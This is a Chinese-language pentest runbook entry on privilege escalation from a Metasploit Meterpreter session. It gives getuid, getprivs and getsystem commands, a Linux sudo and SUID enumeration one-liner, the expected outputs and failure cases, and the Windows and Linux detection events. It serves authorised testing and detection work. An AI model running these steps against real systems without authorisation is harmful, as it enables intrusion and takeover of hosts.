# Meterpreter 提权入口（R-MSF-16）

- 服务：Meterpreter 会话（Linux/Windows 目标） ｜ 端口：— ｜ 动作：确认当前权限上下文并寻找本地提权路径 ｜ 工具：`msfconsole`（`sessions`、`getuid`、`getprivs`、`getsystem`、`shell`、`id`、`sudo`、`find`） ｜ 适用系统与版本：Linux 目标与 Windows 目标；Metasploit Framework 6.5.x（核对版本 6.5.7-dev） ｜ 前提：Meterpreter 会话；先 `getuid` 确认当前权限 ｜ 占位符：`<SESSION_ID>` ｜ 证据状态：靶场实测

## 查看当前权限上下文

`sessions -i <SESSION_ID> -C "getuid"`
条件：进入会话后先确认当前权限；非 root 时大部分系统级动作不可行。
作用：`getuid` 返回 `Server username:` 后的当前会话用户。
`sessions -i <SESSION_ID> -C "getprivs"`
条件：Windows Meterpreter 上用于列出令牌特权；Linux 版不支持该命令，报错属预期。
作用：`getprivs` 列出当前令牌特权；Linux 版回显 `not supported by this Meterpreter type`。

## Linux 的提权思路（文档核对）

`sessions -i <SESSION_ID> -C "shell"`
条件：Linux Meterpreter 没有 `getprivs`/`getsystem` 这类 Windows 令牌模型命令，需要进入目标 shell 做本地枚举时使用。
作用：`shell` 拉起目标系统命令行，之后在 shell 内执行枚举命令。
`id; sudo -l 2>&1 | head; find / -perm -4000 -type f 2>/dev/null | head`
条件：已在目标 shell 内，用于快速枚举本机可提权面；只在授权范围内实测。
作用：`id` 看所属组（`groups` 列表是否含 `(sudo)`），`sudo -l` 列可执行的 sudo 规则，`find -perm -4000` 找 SUID 程序。

## Windows 的 getsystem（文档核对）

`sessions -i <SESSION_ID> -C "getsystem -h"`
条件：Windows 目标且需要先看 `getsystem` 的可选技术时使用；Linux 目标不支持。
作用：`getsystem -h` 列出可用的提权技术选项。
`sessions -i <SESSION_ID> -C "getsystem"`
条件：Windows 目标的 Meterpreter 会话，在授权范围内尝试提升到 SYSTEM。
作用：`getsystem` 基于令牌复制/命名管道等技术提权，失败会回显原因。

## 预期输出与失败分支

- `getuid` 输出 `Server username:` 加当前用户；非 root 时后续动作受限。
- `getprivs` 在 Linux 目标回显 `[-] The "getprivs" command is not supported by this Meterpreter type (x64/linux)`，属预期；Linux Meterpreter 没有 `getprivs`/`getsystem` 这类 Windows 令牌模型命令。
- 是否处于 sudo 组要看会话内 `id` 输出的 `groups` 列表是否含 `(sudo)`。
- 本地提权需逐项核实版本与配置（内核 CVE、sudo 版本、SUID 程序），不能仅凭“在 sudo 组/有 SUID 文件”下结论。
- `getsystem` 只在 Windows 目标有效，基于令牌复制/命名管道等；提升失败会回显原因（如已最高权限、服务创建被拒），失败不等于可无条件换用其他模块，需要看日志。
- `not supported by this Meterpreter type`：Linux 版无该命令，转用 shell 内枚举命令。
- 权限未提升但会话仍在：保留现有会话，按枚举结果评估具体路径（`sudo -l` / SUID / 内核版本）。

## 对应检测观测

- Windows 侧：令牌操纵/特权提升方式的 4672、4624（特殊特权）事件；Linux 侧：sudo 日志、SUID 执行与内核痕迹。

## 来源与许可

- Metasploit Framework 6.5.x 靶场实测（核对版本 6.5.7-dev），`getuid`/`getprivs` 行为为实测；`getsystem` 说明来自 Metasploit 文档；许可 BSD。
